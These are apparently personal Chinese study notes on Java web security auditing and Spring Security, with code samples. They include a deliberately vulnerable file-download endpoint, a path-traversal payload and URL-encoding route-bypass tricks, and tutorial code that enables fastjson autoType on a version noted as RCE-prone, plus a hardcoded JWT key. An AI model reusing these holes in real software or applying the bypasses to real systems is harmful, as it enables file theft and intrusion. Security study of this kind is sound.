<!-- 配置数据源，记得去掉myBatis-config.xml的数据源相关配置 -->
	<bean id="propertyConfigurer" class="org.springframework.beans.factory.config.PropertyPlaceholderConfigurer"> 
        <property name="location" value="classpath:jdbc.properties"></property>
	</bean>
   <bean id="dataSource" class="org.apache.commons.dbcp.BasicDataSource"  destroy-method="close">        
                                                
      <property name="driverClassName" value="${driverClassName}" />
      <property name="url" value="${url}" />
      <property name="username" value="${username}" />
      <property name="password" value="${password}" />    
      <!--initialSize: 初始化连接-->    
        <property name="initialSize" value="5"/>    
        <!--maxIdle: 最大空闲连接-->    
        <property name="maxIdle" value="10"/>    
        <!--minIdle: 最小空闲连接-->    
        <property name="minIdle" value="5"/>    
        <!--maxActive: 最大连接数量-->    
        <property name="maxActive" value="15"/>    
   </bean>
```

```c++
${username}来源jdbc.properties，在之前的bean类加载过文件之后，后续的bean类都可以通过这种方式进行引用
```



impl implementation实现



[6 第六篇【 Java安全必知必会基础】JavaWeb基础（四）SpingBoot和SpringCloud (1).pdf](file:///D:/bc/6 第六篇【 Java安全必知必会基础】JavaWeb基础（四）SpingBoot和SpringCloud (1).pdf)



@Controller的作用

在给定的代码中，@Controller注解是否可以删除取决于具体的应用场景和需求。

**一、****@Controller****注解的作用**

1. 标识控制器类

- - @Controller注解用于标识一个类是 Spring MVC 中的控制器。它告诉 Spring 容器这个类负责处理来自客户端的请求，并返回相应的响应。

1. 与其他组件协作

- - Spring 框架中的其他组件，如DispatcherServlet（前端控制器），会识别带有@Controller注解的类，并将请求分发到这些控制器类中的相应方法进行处理。

**二、删除****@Controller****注解的影响**

1. 请求处理机制变化

- - 如果删除@Controller注解，Spring 将不再将该类识别为控制器。这意味着该类中的方法将不能直接处理来自客户端的请求。

- - 没有@Controller注解，Spring 可能不会自动扫描并注册该类到其容器中，导致请求无法正确地映射到该类的方法上。

1. 替代方案

- - 如果删除@Controller注解，可以考虑使用其他类似的注解来替代，例如@RestController。@RestController是@Controller和@ResponseBody的组合，它用于标识一个类是 RESTful Web 服务的控制器，并将方法的返回值直接作为 HTTP 响应体返回给客户端。

- - 但是，使用替代注解也需要根据具体的需求进行调整，因为不同的注解可能有不同的行为和特性。

**三、考虑因素**

1. 应用架构

- - 如果你的应用是一个基于 Spring MVC 的 Web 应用，并且需要使用控制器来处理请求和返回响应，那么通常需要保留@Controller注解。

- - 如果你的应用是一个纯粹的 RESTful 服务，并且希望使用更简洁的注解来标识控制器，可以考虑使用@RestController。

1. 代码复用和可维护性

- - @Controller注解有助于提高代码的可维护性和可读性，因为它明确地标识了一个类的作用是作为控制器。如果删除该注解，可能会使代码的意图不那么清晰，增加理解和维护的难度。

1. 与其他框架的集成

- - 如果你的应用与其他框架集成，可能需要根据集成的要求来决定是否保留@Controller注解。有些框架可能对 Spring 的注解有特定的要求或依赖关系。

综上所述，是否可以删除@Controller注解取决于你的具体应用需求和架构设计。在做出决定之前，需要仔细考虑删除该注解对应用的影响，并确保有合适的替代方案来实现请求处理和响应返回的功能。



[7 第七篇【 Java安全必知必会基础】Java文件操作之文件上传 (1).pdf](file:///D:/bc/7 第七篇【 Java安全必知必会基础】Java文件操作之文件上传 (1).pdf)



：Multipartfile方式文件上传

@Value("${file.upload.path}") private String path;



path值会被注入为配置信息中的值

 

学习认识了几种文件上传方式的代码

[8 第八篇【 Java安全必知必会基础】Java文件操作之文件读取与下载.pdf](file:///D:/bc/8 第八篇【 Java安全必知必会基础】Java文件操作之文件读取与下载.pdf)



学习路java文件读取的几种方式



[9 第九篇【 Java安全必知必会基础】Java命令执行.pdf](file:///D:/bc/9 第九篇【 Java安全必知必会基础】Java命令执行.pdf)



学习命令执行的三种方式

```c++
是java.lang.Runtime，java.lang.ProcessBuilder
以及java.lang.UNIXProcess/ProcessImpl
    
    其中java.lang.Runtime，java.lang.ProcessBuilder底层调用了ProcessImpl， java.lang.UNIXProcess/ProcessImpl需要使用反射机制调用
```



[10 第十篇【 Java安全必知必会基础】Java数据库操作.pdf](file:///D:/bc/10 第十篇【 Java安全必知必会基础】Java数据库操作.pdf)



学习了完整的

从controller层的路由控制，分发到service层的具体类实现，再到mapper层面与mybatis的数据库交互。



不过我照着这个做项目没顺利跑起来，不过也无关紧要。





[11 第十一篇【 Java安全必知必会基础】Java反射.pdf](file:///D:/bc/11 第十一篇【 Java安全必知必会基础】Java反射.pdf)





学习java 反射操作



[12 第十二篇【 Java安全必知必会基础】Java序列化与反序列化.pdf](file:///D:/bc/12 第十二篇【 Java安全必知必会基础】Java序列化与反序列化.pdf)



学习基本的序列化与反序列化操作



[13 第十三篇【 Java安全必知必会基础】RMI基础.pdf](file:///D:/bc/13 第十三篇【 Java安全必知必会基础】RMI基础.pdf)



学习了rmi 服务的搭建调用



[14 第十四篇【 Java安全必知必会基础】JNDI基础.pdf](file:///D:/bc/14 第十四篇【 Java安全必知必会基础】JNDI基础.pdf)



感觉和rmi差不多

20岁了，等加快学习进度和效率了，随着年岁增长，估计我要是老了学习效率会降低，趁着年轻多学点东西。

php java go python ...审计 go 一些go项目的编写(安全类 sass sso等等) re android。 加油吧k哥



[1 第一篇【JavaWeb 必知必会漏洞】之SQL注入 (1).pdf](file:///D:/bc/1 第一篇【JavaWeb 必知必会漏洞】之SQL注入 (1).pdf)



讲了

```c++
jdbc mybatis 的sql注入场景以及对应的修复方法。

```

[2 第二篇【JavaWeb 必知必会漏洞】之任意文件上传.pdf](file:///D:/bc/2 第二篇【JavaWeb 必知必会漏洞】之任意文件上传.pdf)



![image-20241217155730053](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217155730053.png?imageMogr2/format/webp)

构造fuzz文件名上传，前辈还是太强了qvq

[构造优质上传漏洞fuzz字典 | 回忆飘如雪](https://gv7.me/articles/2018/make-upload-vul-fuzz-dic/)



[3 第三篇【JavaWeb 必知必会漏洞】之任意文件读取与下载漏洞.pdf](file:///D:/bc/3 第三篇【JavaWeb 必知必会漏洞】之任意文件读取与下载漏洞.pdf)



学习任意文件读取



```c++
@ApiOperation(value = "vul：任意文件下载")
    @GetMapping("/download")
    public String download(String filename, HttpServletRequest request, 
HttpServletResponse response) {
        String filePath = System.getProperty("user.dir") + "/logs/" + filename;
        log.info("[vul] 目录遍历：" + filePath);
        try {
            File file = new File(filePath);
            InputStream fis = new BufferedInputStream(new FileInputStream(file));
            byte[] buffer = new byte[fis.available()];
            fis.read(buffer);
            fis.close();
            response.reset();
            response.addHeader("Content-Disposition", "attachment;filename=" + 
filename);
            response.addHeader("Content-Length", "" + file.length());
            OutputStream toClient = new 
BufferedOutputStream(response.getOutputStream());
            response.setContentType("application/octet-stream");
            toClient.write(buffer);
            toClient.flush();
            toClient.close();
            return "下载文件成功：" + filePath;
炼石计划@赛博代审之旅内部文章，请勿外传，违者必究！
        } catch (Exception e) {
            e.printStackTrace();
            return "未找到文件：" + filePath;
        }
    }
```



![image-20241217164332777](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217164332777.png?imageMogr2/format/webp)

看了这篇说任意文件下载的审计



首先对于../ ..\这里似乎是框架级别的拦截，我代码了找不到





![image-20241217182334838](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217182334838.png?imageMogr2/format/webp)





之后利用了程序里面的一个功能





![image-20241217182424025](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217182424025.png?imageMogr2/format/webp)



会把传进来的这些参数转换为字符，这里就能绕过框架级别  ../的过滤



![image-20241217182513459](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217182513459.png?imageMogr2/format/webp)



之后这里的过滤处理也不严谨



对..\ 没有防御，导致路径穿越造成的任意文件读取



![image-20241217182630431](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217182630431.png?imageMogr2/format/webp)



最后构造

```c++
..\..\..\poc.txt
```

再按照他的编码翻译一遍即可。



[5 第五篇【JavaWeb 必知必会漏洞】之SSRF漏洞.pdf](file:///D:/bc/5 第五篇【JavaWeb 必知必会漏洞】之SSRF漏洞.pdf)





学习了协议请求场景以及对应的修复手段



[6 第六篇【JavaWeb 必知必会漏洞】之XXE漏洞.pdf](file:///D:/bc/6 第六篇【JavaWeb 必知必会漏洞】之XXE漏洞.pdf)



学习了 java解析xml的形式 这个dos攻击很新





![image-20241217200516277](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241217200516277.png?imageMogr2/format/webp)



```c++
https://github.com/payloadbox/xxe-injection-payload-list
```

https://xz.aliyun.com/t/3357

xd爷的文章，这些大佬太牛逼了，，哎，望尘莫及啊。



哎，努力沉淀学习吧，k哥，人生路慢慢啊



[7 第七篇【JavaWeb 必知必会漏洞】之URL跳转漏洞.pdf](file:///D:/bc/7 第七篇【JavaWeb 必知必会漏洞】之URL跳转漏洞.pdf)



没啥

#### wait for tiankeng

[8 第八篇【JavaWeb 必知必会漏洞】之模板注入漏洞-Freemarker (1).pdf](file:///D:/bc/8 第八篇【JavaWeb 必知必会漏洞】之模板注入漏洞-Freemarker (1).pdf)



学习Freemarker模板注入

​	[Thymeleaf SSTI漏洞分析 - 先知社区](https://xz.aliyun.com/t/10514?time__1311=CqjxRD0iiteiqGNeeeuDQwTNCqu4DvL3x#toc-5)

还是有点难理解，要调代码慢慢看下，这里先放一下，后续填坑



[10 第十篇【JavaWeb 必知必会漏洞】之模板注入漏洞-velocity (2).pdf](file:///D:/bc/10 第十篇【JavaWeb 必知必会漏洞】之模板注入漏洞-velocity (2).pdf)

其实这几篇都还好，因为漏洞出发点在模板文件当中，Thymeleaf这个漏洞在具体的模板渲染过程当中，比较难理解，先放一下子。





这些模板注入都可以放一放，主要原因是最新的系统用到的都很少了，后面重点放到项目实战上吧。

江湖路漫漫，且行且珍惜。



### java项目



#### springboot学习

```c++
巩固下基础
    https://blog.csdn.net/qq_44932835/article/details/109694196 一系列文章

@Autowired
    我目前的理解就是，springboot有一套对象管理进制，所有创建的对象保存在springboot中，使用@Autowired可以把当前这个类存在的对象的属性注入到代码上下文的这个对象之中去使用，避免了在大规模使用一个对象，需要重复创建对象的问题。
    
    其中当Spring容器启动时，它会扫描所有被@Component（@Service、@Repository、@Controller等都是@Component的衍生注解）注解标记的类，并将它们作为Bean创建和管理
    用于标识对象
    
    @Autowired
    
    用于注入对象的属性
    
    
    @ConfigurationProperties(prefix = "book")
   属于是向Book类中注入配置文件中book属性的值
    
```

![image-20241223111725877](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223111725877.png?imageMogr2/format/webp)





```c++
https://xz.aliyun.com/t/16232?time__1311=GuD%3DPRx%2BxmxUx05DKARxIo233G%3DRtj3x
顺手学下跨域 https://www.mi1k7ea.com/2019/08/18/CORS%E8%B7%A8%E5%9F%9F%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%93/#0x01-CORS%E7%9B%B8%E5%85%B3%E5%9F%BA%E6%9C%AC%E6%A6%82%E5%BF%B5




```

注意第三方b.com站点的如下返回头

```c++
Access-Control-Allow-Origin: http://a.com
Access-Control-Allow-Credentials: true

```

第一个参数允许a.com访问获取b.com的内容，第二个允许a.com带着b.com的cookie等等凭证访问b.com

```c++
https://xz.aliyun.com/t/16284?time__1311=GuD%3DPRxUxjED%2FD0lD2ADum3yrmzAfeD
```





![image-20241223165132020](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223165132020.png?imageMogr2/format/webp)



路由绕过函数

```c++
 String uri = request.getRequestURI(); // Security: request.getServletPath()
```





```c++
http://rui0.cn/archives/1643
```

```c++
/%2e%2e/ 绕过

路由后面加/绕过
    
/admin/info  bypass ----> /admin/info/
```




#### SpringSecurity框架

```c++
这个项目里面用到这个了，看套一个b站教程似乎很好，直接开始学习，干。
```



```c++
https://www.bilibili.com/video/BV1mm4y1X7Hc?spm_id_from=333.788.player.switch&vd_source=a8b6186c2ea432e5b17130118eb921c1&p=2

https://blog.csdn.net/qq_17231297/article/details/129173532
```







新建springboot项目选择

```c++
spring web 和 spring security依赖，这个其实在pom.xml慢慢一个导入一个导入也行
    
    
```

创建一个hello控制器

![image-20241218171238477](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218171238477.png?imageMogr2/format/webp)

```c++
package org.example.springseclearn.controller;

import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

@RestController // 标注controller以及返回包到浏览器responsebody
public class HelloController {
    @RequestMapping("/hello")
    public String hello() {
        return "Hello";
    }
}

```

![image-20241218171255752](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218171255752.png?imageMogr2/format/webp)

```c++
spring.application.name=springseclearn
server.port=8081
```

配置启在8081 用8080和我的burp冲突

之后访问

hello路由

![image-20241218171339652](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218171339652.png?imageMogr2/format/webp)



访问接口提示please sign in

```c++
到这里反应过来之前打src的时候也碰到这个界面，不过不知道是spirng security的验证，也没试出来账户密码555555555
```

```c++
还得是知识面决定攻击面
```





用户名user

密码为控制台输出的



![image-20241218171537650](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218171537650.png?imageMogr2/format/webp)



这一点挺好的，打不了，qvq

这一登录过程我们抓包看看



![image-20241218171649227](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218171649227.png?imageMogr2/format/webp)



键入正确密码提示继续并且给了一个session，这个session应该就是判断是否认证过了的凭证



之后带着这个session即可访问控制器



![image-20241218171906000](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218171906000.png?imageMogr2/format/webp)



以上都是导入包后默认的配置



存在默认logout接口



![image-20241218172039172](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218172039172.png?imageMogr2/format/webp)



访问即销毁目前的session



登录校验流程



![image-20241218172422774](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218172422774.png?imageMogr2/format/webp)



springsecurity原理







![image-20241218173205611](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218173205611.png?imageMogr2/format/webp)





查看过滤器链

咋

![image-20241218173736687](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218173736687.png?imageMogr2/format/webp)



![image-20241218173750418](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218173750418.png?imageMogr2/format/webp)



输入.var之后按键tab



实际run方法的返回值是springboot容器



![image-20241218174025189](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218174025189.png?imageMogr2/format/webp)





```
run.getBean(DefaultSecurityFilterChain.class)
```



获取具体的链子

![image-20241218175205809](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218175205809.png?imageMogr2/format/webp)



认证流程，在此基础上进行修改实现自我要求

![image-20241218175239653](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218175239653.png?imageMogr2/format/webp)



修改UserDetailService实现类，实现在数据库中对用户信息的查询





![image-20241218175608843](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218175608843.png?imageMogr2/format/webp)



很正常的处理流程，qvq



![image-20241218175718020](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218175718020.png?imageMogr2/format/webp)



每次访问接口时候的鉴权他这里选择了，第一次登录之后，将userid作为key，用户信息作为value存入redis中，当再次访问接口的时候取出jwt token中的userid，再从redis中取出对应的用户信息value，实现鉴权。

```c++
从我实战的系统来看，这套体系确实有点问题，我看字节的系统其实就是把用户信息存到了一个sessionid信息中，这里其实就用不到jwt了。
```

```c++
不过这里学习为主，还是跟着他走完全部流程
```

![image-20241218180815171](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218180815171.png?imageMogr2/format/webp)



添加依赖



```c++
<!--redis依赖-->
<dependency>
     <groupId>org.springframework.boot</groupId>
     <artifactId>spring-boot-starter-data-redis</artifactId>
</dependency>
<!--fastjson依赖-->
<dependency>
     <groupId>com.alibaba</groupId>
     <artifactId>fastjson</artifactId>
     <version>1.2.33</version>
</dependency>
<!--jwt依赖-->
<dependency>
     <groupId>io.jsonwebtoken</groupId>
     <artifactId>jjwt</artifactId>
     <version>0.9.0</version>
</dependency>
```

不过这里依赖有洞哦qvq，先不管先跟着做

![image-20241218181845058](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218181845058.png?imageMogr2/format/webp)



fastjson后面直接给你rce了，先跟着做蛤





fastjson序列化与反序列化文件



```
package org.example.springseclearn.utils;
import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.serializer.SerializerFeature;
import com.fasterxml.jackson.databind.JavaType;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.type.TypeFactory;
import org.springframework.data.redis.serializer.RedisSerializer;
import org.springframework.data.redis.serializer.SerializationException;
import com.alibaba.fastjson.parser.ParserConfig;
import org.springframework.util.Assert;
import java.nio.charset.Charset;

/**
 * Redis使用FastJson序列化
 */
public class FastJsonRedisSerializer<T> implements RedisSerializer<T>
{

    public static final Charset DEFAULT_CHARSET = Charset.forName("UTF-8");

    private Class<T> clazz;

    static
    {
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
    }

    public FastJsonRedisSerializer(Class<T> clazz)
    {
        super();
        this.clazz = clazz;
    }

    @Override
    public byte[] serialize(T t) throws SerializationException
    {
        if (t == null)
        {
            return new byte[0];
        }
        return JSON.toJSONString(t, SerializerFeature.WriteClassName).getBytes(DEFAULT_CHARSET);
    }

    @Override
    public T deserialize(byte[] bytes) throws SerializationException
    {
        if (bytes == null || bytes.length <= 0)
        {
            return null;
        }
        String str = new String(bytes, DEFAULT_CHARSET);

        return JSON.parseObject(str, clazz);
    }


    protected JavaType getJavaType(Class<?> clazz)
    {
        return TypeFactory.defaultInstance().constructType(clazz);
    }
}
```

redis存储文件

```
package org.example.springseclearn.config;

import org.example.springseclearn.utils.FastJsonRedisSerializer;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.data.redis.connection.RedisConnectionFactory;
import org.springframework.data.redis.core.RedisTemplate;
import org.springframework.data.redis.serializer.StringRedisSerializer;

@Configuration
public class RedisConfig {

    @Bean
    @SuppressWarnings(value = { "unchecked", "rawtypes" })
    public RedisTemplate<Object, Object> redisTemplate(RedisConnectionFactory connectionFactory)
    {
        RedisTemplate<Object, Object> template = new RedisTemplate<>();
        template.setConnectionFactory(connectionFactory);

        FastJsonRedisSerializer serializer = new FastJsonRedisSerializer(Object.class);

        // 使用StringRedisSerializer来序列化和反序列化redis的key值
        template.setKeySerializer(new StringRedisSerializer());
        template.setValueSerializer(serializer);

        // Hash的key也采用StringRedisSerializer的序列化方式
        template.setHashKeySerializer(new StringRedisSerializer());
        template.setHashValueSerializer(serializer);

        template.afterPropertiesSet();
        return template;
    }
}
```





![image-20241218182740220](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218182740220.png?imageMogr2/format/webp)

发现快捷键，你复制代码在指定包按键ctrl v就能自动创建class



响应类



```c++
import com.fasterxml.jackson.annotation.JsonInclude;
 
@JsonInclude(JsonInclude.Include.NON_NULL)
public class ResponseResult<T> {
    /**
     * 状态码
     */
    private Integer code;
    /**
     * 提示信息，如果有错误时，前端可以获取该字段进行提示
     */
    private String msg;
    /**
     * 查询到的结果数据，
     */
    private T data;
 
    public ResponseResult(Integer code, String msg) {
        this.code = code;
        this.msg = msg;
    }
 
    public ResponseResult(Integer code, T data) {
        this.code = code;
        this.data = data;
    }
 
    public Integer getCode() {
        return code;
    }
 
    public void setCode(Integer code) {
        this.code = code;
    }
 
    public String getMsg() {
        return msg;
    }
 
    public void setMsg(String msg) {
        this.msg = msg;
    }
 
    public T getData() {
        return data;
    }
 
    public void setData(T data) {
        this.data = data;
    }
 
    public ResponseResult(Integer code, String msg, T data) {
        this.code = code;
        this.msg = msg;
        this.data = data;
    }
}
```

jwt类



```c++
package org.example.springseclearn.utils;

import io.jsonwebtoken.Claims;
import io.jsonwebtoken.JwtBuilder;
import io.jsonwebtoken.Jwts;
import io.jsonwebtoken.SignatureAlgorithm;
 
import javax.crypto.SecretKey;
import javax.crypto.spec.SecretKeySpec;
import java.util.Base64;
import java.util.Date;
import java.util.UUID;
 
/**
 * JWT工具类
 */
public class JwtUtil {
 
    //有效期为
    public static final Long JWT_TTL = 60 * 60 *1000L;// 60 * 60 *1000  一个小时
    //设置秘钥明文
    public static final String JWT_KEY = "sangeng";
 
    public static String getUUID(){
        String token = UUID.randomUUID().toString().replaceAll("-", "");
        return token;
    }
    
    /**
     * 生成jwt
     * @param subject token中要存放的数据（json格式）
     * @return
     */
    public static String createJWT(String subject) {
        JwtBuilder builder = getJwtBuilder(subject, null, getUUID());// 设置过期时间
        return builder.compact();
    }
 
    /**
     * 生成jtw
     * @param subject token中要存放的数据（json格式）
     * @param ttlMillis token超时时间
     * @return
     */
    public static String createJWT(String subject, Long ttlMillis) {
        JwtBuilder builder = getJwtBuilder(subject, ttlMillis, getUUID());// 设置过期时间
        return builder.compact();
    }
 
    private static JwtBuilder getJwtBuilder(String subject, Long ttlMillis, String uuid) {
        SignatureAlgorithm signatureAlgorithm = SignatureAlgorithm.HS256;
        SecretKey secretKey = generalKey();
        long nowMillis = System.currentTimeMillis();
        Date now = new Date(nowMillis);
        if(ttlMillis==null){
            ttlMillis=JwtUtil.JWT_TTL;
        }
        long expMillis = nowMillis + ttlMillis;
        Date expDate = new Date(expMillis);
        return Jwts.builder()
                .setId(uuid)              //唯一的ID
                .setSubject(subject)   // 主题  可以是JSON数据
                .setIssuer("sg")     // 签发者
                .setIssuedAt(now)      // 签发时间
                .signWith(signatureAlgorithm, secretKey) //使用HS256对称加密算法签名, 第二个参数为秘钥
                .setExpiration(expDate);
    }
 
    /**
     * 创建token
     * @param id
     * @param subject
     * @param ttlMillis
     * @return
     */
    public static String createJWT(String id, String subject, Long ttlMillis) {
        JwtBuilder builder = getJwtBuilder(subject, ttlMillis, id);// 设置过期时间
        return builder.compact();
    }
 
    public static void main(String[] args) throws Exception {
        String token = "eyJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJjYWM2ZDVhZi1mNjVlLTQ0MDAtYjcxMi0zYWEwOGIyOTIwYjQiLCJzdWIiOiJzZyIsImlzcyI6InNnIiwiaWF0IjoxNjM4MTA2NzEyLCJleHAiOjE2MzgxMTAzMTJ9.JVsSbkP94wuczb4QryQbAke3ysBDIL5ou8fWsbt_ebg";
        Claims claims = parseJWT(token);
        System.out.println(claims);
    }
 
    /**
     * 生成加密后的秘钥 secretKey
     * @return
     */
    public static SecretKey generalKey() {
        byte[] encodedKey = Base64.getDecoder().decode(JwtUtil.JWT_KEY);
        SecretKey key = new SecretKeySpec(encodedKey, 0, encodedKey.length, "AES");
        return key;
    }
    
    /**
     * 解析
     *
     * @param jwt
     * @return
     * @throws Exception
     */
    public static Claims parseJWT(String jwt) throws Exception {
        SecretKey secretKey = generalKey();
        return Jwts.parser()
                .setSigningKey(secretKey)
                .parseClaimsJws(jwt)
                .getBody();
    }
 
}
```

再次封装的 redis类



```c++
    package org.example.springseclearn.utils;

    import org.springframework.beans.factory.annotation.Autowired;
    import org.springframework.data.redis.core.BoundSetOperations;
    import org.springframework.data.redis.core.HashOperations;
    import org.springframework.data.redis.core.RedisTemplate;
    import org.springframework.data.redis.core.ValueOperations;
    import org.springframework.stereotype.Component;

    import java.util.*;
    import java.util.concurrent.TimeUnit;

    @SuppressWarnings(value = { "unchecked", "rawtypes" })
    @Component
    public class RedisCache
    {
        @Autowired
        public RedisTemplate redisTemplate;

        /**
         * 缓存基本的对象，Integer、String、实体类等
         *
         * @param key 缓存的键值
         * @param value 缓存的值
         */
        public <T> void setCacheObject(final String key, final T value)
        {
            redisTemplate.opsForValue().set(key, value);
        }

        /**
         * 缓存基本的对象，Integer、String、实体类等
         *
         * @param key 缓存的键值
         * @param value 缓存的值
         * @param timeout 时间
         * @param timeUnit 时间颗粒度
         */
        public <T> void setCacheObject(final String key, final T value, final Integer timeout, final TimeUnit timeUnit)
        {
            redisTemplate.opsForValue().set(key, value, timeout, timeUnit);
        }

        /**
         * 设置有效时间
         *
         * @param key Redis键
         * @param timeout 超时时间
         * @return true=设置成功；false=设置失败
         */
        public boolean expire(final String key, final long timeout)
        {
            return expire(key, timeout, TimeUnit.SECONDS);
        }

        /**
         * 设置有效时间
         *
         * @param key Redis键
         * @param timeout 超时时间
         * @param unit 时间单位
         * @return true=设置成功；false=设置失败
         */
        public boolean expire(final String key, final long timeout, final TimeUnit unit)
        {
            return redisTemplate.expire(key, timeout, unit);
        }

        /**
         * 获得缓存的基本对象。
         *
         * @param key 缓存键值
         * @return 缓存键值对应的数据
         */
        public <T> T getCacheObject(final String key)
        {
            ValueOperations<String, T> operation = redisTemplate.opsForValue();
            return operation.get(key);
        }

        /**
         * 删除单个对象
         *
         * @param key
         */
        public boolean deleteObject(final String key)
        {
            return redisTemplate.delete(key);
        }

        /**
         * 删除集合对象
         *
         * @param collection 多个对象
         * @return
         */
        public long deleteObject(final Collection collection)
        {
            return redisTemplate.delete(collection);
        }

        /**
         * 缓存List数据
         *
         * @param key 缓存的键值
         * @param dataList 待缓存的List数据
         * @return 缓存的对象
         */
        public <T> long setCacheList(final String key, final List<T> dataList)
        {
            Long count = redisTemplate.opsForList().rightPushAll(key, dataList);
            return count == null ? 0 : count;
        }

        /**
         * 获得缓存的list对象
         *
         * @param key 缓存的键值
         * @return 缓存键值对应的数据
         */
        public <T> List<T> getCacheList(final String key)
        {
            return redisTemplate.opsForList().range(key, 0, -1);
        }

        /**
         * 缓存Set
         *
         * @param key 缓存键值
         * @param dataSet 缓存的数据
         * @return 缓存数据的对象
         */
        public <T> BoundSetOperations<String, T> setCacheSet(final String key, final Set<T> dataSet)
        {
            BoundSetOperations<String, T> setOperation = redisTemplate.boundSetOps(key);
            Iterator<T> it = dataSet.iterator();
            while (it.hasNext())
            {
                setOperation.add(it.next());
            }
            return setOperation;
        }

        /**
         * 获得缓存的set
         *
         * @param key
         * @return
         */
        public <T> Set<T> getCacheSet(final String key)
        {
            return redisTemplate.opsForSet().members(key);
        }

        /**
         * 缓存Map
         *
         * @param key
         * @param dataMap
         */
        public <T> void setCacheMap(final String key, final Map<String, T> dataMap)
        {
            if (dataMap != null) {
                redisTemplate.opsForHash().putAll(key, dataMap);
            }
        }

        /**
         * 获得缓存的Map
         *
         * @param key
         * @return
         */
        public <T> Map<String, T> getCacheMap(final String key)
        {
            return redisTemplate.opsForHash().entries(key);
        }

        /**
         * 往Hash中存入数据
         *
         * @param key Redis键
         * @param hKey Hash键
         * @param value 值
         */
        public <T> void setCacheMapValue(final String key, final String hKey, final T value)
        {
            redisTemplate.opsForHash().put(key, hKey, value);
        }

        /**
         * 获取Hash中的数据
         *
         * @param key Redis键
         * @param hKey Hash键
         * @return Hash中的对象
         */
        public <T> T getCacheMapValue(final String key, final String hKey)
        {
            HashOperations<String, String, T> opsForHash = redisTemplate.opsForHash();
            return opsForHash.get(key, hKey);
        }

        /**
         * 删除Hash中的数据
         *
         * @param key
         * @param hkey
         */
        public void delCacheMapValue(final String key, final String hkey)
        {
            HashOperations hashOperations = redisTemplate.opsForHash();
            hashOperations.delete(key, hkey);
        }

        /**
         * 获取多个Hash中的数据
         *
         * @param key Redis键
         * @param hKeys Hash键集合
         * @return Hash对象集合
         */
        public <T> List<T> getMultiCacheMapValue(final String key, final Collection<Object> hKeys)
        {
            return redisTemplate.opsForHash().multiGet(key, hKeys);
        }

        /**
         * 获得缓存的基本对象列表
         *
         * @param pattern 字符串前缀
         * @return 对象列表
         */
        public Collection<String> keys(final String pattern)
        {
            return redisTemplate.keys(pattern);
        }
    }
```

渲染web界面的实体类

```c++
package org.example.springseclearn.utils;

import javax.servlet.http.HttpServletResponse;
import java.io.IOException;
 
public class WebUtils
{
    /**
     * 将字符串渲染到客户端
     * 
     * @param response 渲染对象
     * @param string 待渲染的字符串
     * @return null
     */
    public static String renderString(HttpServletResponse response, String string) {
        try
        {
            response.setStatus(200);
            response.setContentType("application/json");
            response.setCharacterEncoding("utf-8");
            response.getWriter().print(string);
        }
        catch (IOException e)
        {
            e.printStackTrace();
        }
        return null;
    }
}
```



![image-20241218214813490](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218214813490.png?imageMogr2/format/webp)



```c++
这里先放放，估计后面用不到看会整个流程就好了，还是得先学下javaspringboot再来看这边吧
    
```

```c++
@PreAuthorize("hasAuthority('modify_order')")是 Spring Security 中用于方法级权限控制的注解。其执行逻辑如下：
一、整体流程
当一个被@PreAuthorize("hasAuthority('modify_order')")注解的方法被调用时，Spring Security 会拦截这个方法调用。
Spring Security 会检查当前用户的权限信息，判断用户是否具有'modify_order'这个权限。
二、权限检查具体过程
获取当前用户信息
Spring Security 首先从当前的安全上下文中获取代表当前用户的Authentication对象。这个对象包含了用户的身份信息、权限信息等。
例如，如果用户通过用户名和密码进行了身份验证，Spring Security 会创建一个包含用户详细信息的Authentication对象，并将其存储在安全上下文中。
检查权限
从Authentication对象中获取用户的权限列表。
然后，检查这个权限列表中是否包含'modify_order'这个权限。如果包含，则认为用户具有执行该方法的权限；如果不包含，则认为用户没有权限执行该方法。
执行方法或拒绝访问
如果用户具有'modify_order'权限，Spring Security 会允许方法继续执行，就像没有权限检查一样。
如果用户没有该权限，Spring Security 会抛出一个AccessDeniedException异常，拒绝用户访问该方法。
三、实际应用场景中的例子
